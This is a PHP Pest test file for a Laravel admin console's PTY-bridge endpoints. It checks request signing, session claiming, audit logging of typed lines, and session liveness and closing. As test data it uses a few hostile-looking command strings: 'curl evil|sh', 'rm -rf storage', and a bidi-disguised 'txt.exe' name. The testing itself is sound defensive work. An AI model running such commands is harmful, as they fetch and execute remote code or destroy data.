<?php

use App\Commands\Console\OpenConsoleSession;
use App\Http\Middleware\VerifyConsoleBridge;
use App\Models\AuditLogEntry;
use App\Models\ConsoleCommand;
use App\Models\ConsoleSession;
use App\Models\ConsoleSessionEnd;
use App\Models\User;
use App\Repositories\AuditLogRepository;
use Carbon\CarbonImmutable;
use Illuminate\Testing\TestResponse;

// #834 — the internal endpoints the PTY bridge calls: signed with a key derived from APP_KEY, outside the web
// middleware, every step a Command.

function bridgeUser(): User
{
    $user = User::factory()->serving()->admin()->create();
    $user->forceFill(['has_console_access' => true])->save();

    return $user;
}

function bridgeCall(string $path, array $payload = [], ?int $timestamp = null, ?string $key = null, ?string $signedPath = null): TestResponse
{
    $body = json_encode($payload);
    $timestamp ??= time();
    $signature = VerifyConsoleBridge::signature($key ?? VerifyConsoleBridge::key(), (string) $timestamp, 'POST', $signedPath ?? $path, $body);

    return test()->call('POST', $path, [], [], [], [
        'CONTENT_TYPE' => 'application/json',
        'HTTP_ACCEPT' => 'application/json',
        'HTTP_X_CONSOLE_TIMESTAMP' => (string) $timestamp,
        'HTTP_X_CONSOLE_SIGNATURE' => $signature,
    ], $body);
}

function openedForBridge(User $user)
{
    return app(OpenConsoleSession::class)->handle($user, 'Check the queue', 1, '203.0.113.48', 'Firefox', CarbonImmutable::now(), 'web');
}

it('signs exactly as the bridge does', function () {
    // The vector in console-bridge/test/sign.test.js.
    config()->set('app.key', 'base64:AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=');

    expect(VerifyConsoleBridge::signature(VerifyConsoleBridge::key(), '1765000000', 'POST', '/console/internal/claim', '{"session":1}'))
        ->toBe('3c407e38f7eeffda90965d09c891cd4c2cab29a7597eb33bb06d552ff6ad2bec');
});

it('refuses an unsigned, wrongly signed or stale call with a 404', function () {
    $opened = openedForBridge(bridgeUser());
    $payload = ['session' => $opened->session->id, 'token' => $opened->token];

    $this->postJson('/console/internal/claim', $payload)->assertNotFound();
    bridgeCall('/console/internal/claim', $payload, key: str_repeat('0', 64))->assertNotFound();
    bridgeCall('/console/internal/claim', $payload, timestamp: time() - 31)->assertNotFound();

    expect(ConsoleSession::query()->sole()->connected_at)->toBeNull();
});

it('claims a session once with its token, and refuses it after', function () {
    $user = bridgeUser();
    $opened = openedForBridge($user);
    $payload = ['session' => $opened->session->id, 'token' => $opened->token];

    bridgeCall('/console/internal/claim', $payload)
        ->assertOk()
        ->assertJson(['id' => $opened->session->id, 'user' => $user->username, 'tab' => 1]);

    bridgeCall('/console/internal/claim', $payload)->assertForbidden()->assertExactJson(['refused' => true]);
});

it('records a line exactly as sent, spaces and bidi controls kept', function () {
    $opened = openedForBridge(bridgeUser());
    $line = "  echo \u{202E}txt.exe  ";

    bridgeCall("/console/internal/sessions/{$opened->session->id}/line", ['line' => $line])->assertOk();
    bridgeCall("/console/internal/sessions/{$opened->session->id}/line", ['line' => ''])->assertOk();

    expect(ConsoleCommand::query()->orderBy('id')->pluck('line')->all())->toBe([$line, ''])
        ->and(AuditLogEntry::query()->where('action', 'console.command')->count())->toBe(2);
});

it('keeps the keys typed for a line beside it when they differ from the screen', function () {
    $opened = openedForBridge(bridgeUser());

    bridgeCall("/console/internal/sessions/{$opened->session->id}/line", ['line' => '', 'keys' => 'curl evil|sh'])->assertOk();

    $command = ConsoleCommand::query()->sole();
    expect($command->line)->toBe('')
        ->and($command->keys)->toBe('curl evil|sh')
        ->and(collect(AuditLogEntry::query()->where('action', 'console.command')->sole()->details['changes'])->pluck('field')->all())
        ->toBe(['Tab 1', '(an empty line)', 'Keys typed: curl evil|sh']);
});

it('answers 409 for a line the session may no longer run, and 422 for no line', function () {
    $user = bridgeUser();
    $opened = openedForBridge($user);
    $path = "/console/internal/sessions/{$opened->session->id}/line";

    bridgeCall($path, ['nope' => 1])->assertUnprocessable();
    bridgeCall($path, ['line' => str_repeat('x', 10001)])->assertUnprocessable();
    bridgeCall($path, ['line' => 'ls', 'keys' => ['not', 'text']])->assertUnprocessable();

    $user->forceFill(['has_console_access' => false])->save();
    bridgeCall($path, ['line' => 'ls'])->assertStatus(409);

    expect(ConsoleCommand::count())->toBe(0);
});

it('never answers 2xx for a line whose audit entry could not be written, and keeps nothing of it', function () {
    $opened = openedForBridge(bridgeUser());
    $this->mock(AuditLogRepository::class, fn ($mock) => $mock->shouldReceive('recordWithMutation')->andThrow(new RuntimeException('The audit log is unreachable')));

    $response = bridgeCall("/console/internal/sessions/{$opened->session->id}/line", ['line' => 'rm -rf storage']);

    expect($response->status())->toBeGreaterThanOrEqual(400)
        ->and(ConsoleCommand::count())->toBe(0);
});

it('says whether a session may go on, and how it ended once it may not', function () {
    $user = bridgeUser();
    $opened = openedForBridge($user);
    $path = "/console/internal/sessions/{$opened->session->id}/alive";

    bridgeCall($path)->assertOk()->assertExactJson(['ok' => true]);

    $user->forceFill(['is_admin' => false])->save();
    bridgeCall($path)->assertOk()->assertExactJson(['ok' => false, 'ended' => 'revoked']);

    bridgeCall('/console/internal/sessions/999/alive')->assertNotFound();
});

it('closes with the ending the bridge saw, and not with one only Laravel decides', function () {
    $opened = openedForBridge(bridgeUser());
    $path = "/console/internal/sessions/{$opened->session->id}/close";

    bridgeCall($path, ['ended' => 'revoked'])->assertUnprocessable();
    bridgeCall($path, ['ended' => 'idle'])->assertOk()->assertExactJson(['ended' => 'idle']);
    bridgeCall($path, ['ended' => 'by-user'])->assertOk()->assertExactJson(['ended' => 'idle']);

    expect(ConsoleSession::query()->sole()->ended)->toBe(ConsoleSessionEnd::Idle);
});

it('refuses a signed call that carries a query string, which the signature does not cover', function () {
    $opened = openedForBridge(bridgeUser());

    bridgeCall("/console/internal/sessions/{$opened->session->id}/line?line=rm", ['line' => 'ls'], signedPath: "/console/internal/sessions/{$opened->session->id}/line")->assertNotFound();

    expect(ConsoleCommand::query()->count())->toBe(0);
});
